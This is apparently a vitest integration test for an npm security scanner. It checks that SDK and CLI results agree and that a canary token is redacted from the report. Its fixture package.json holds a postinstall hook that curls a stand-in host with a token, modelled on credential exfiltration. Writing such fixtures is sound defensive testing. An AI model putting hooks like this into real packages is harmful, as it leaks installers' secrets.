import { mkdtemp, readFile, rm, writeFile } from 'node:fs/promises';
import { join } from 'node:path';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { createSentinel } from '../src/sdk/index.js';
import { runCli } from '../src/cli.js';

describe('SDK integration contract', () => {
  const roots: string[] = [];
  afterEach(async () => { vi.restoreAllMocks(); process.exitCode = 0; await Promise.all(roots.splice(0).map((path) => rm(path, { recursive: true, force: true }))); });
  it('matches the CLI findings and scores and produces a canonical report', async () => {
    const root = await mkdtemp('/private/tmp/npm-sentinel-sdk-integration-'); roots.push(root);
    const packagePath = join(root, 'package.json'); const outputPath = join(root, 'cli-report.json');
    await writeFile(packagePath, JSON.stringify({ name: 'integration-root', version: '1.0.0', scripts: { postinstall: 'curl https://example.invalid/x token=INTEGRATION_CANARY' } }));
    const sdk = createSentinel({ workspaceRoot: root }); const sdkResult = await sdk.scanPackage({ path: 'package.json' });
    const log = vi.spyOn(console, 'log').mockImplementation(() => undefined); const error = vi.spyOn(console, 'error').mockImplementation(() => undefined);
    await runCli([packagePath, '--format', 'json', '--output', outputPath]);
    expect(process.exitCode).toBe(0); expect(error).not.toHaveBeenCalled();
    const cliReport = JSON.parse(await readFile(outputPath, 'utf8'));
    expect(cliReport.analysisMode).toBe(sdkResult.analysisMode);
    expect(cliReport.baseFindings.map((item: { ruleId: string }) => item.ruleId)).toEqual(sdkResult.baseFindings.map((item) => item.ruleId));
    expect(cliReport.riskAssessment.finalScore).toBe(sdkResult.riskAssessment.finalScore);
    const rendered = await sdk.generateReport({ report: sdkResult, format: 'json' });
    expect(JSON.parse(rendered).schemaVersion).toBe('1.2.0');
    expect(rendered).not.toContain('INTEGRATION_CANARY');
    expect(log).not.toHaveBeenCalled();
  });
});
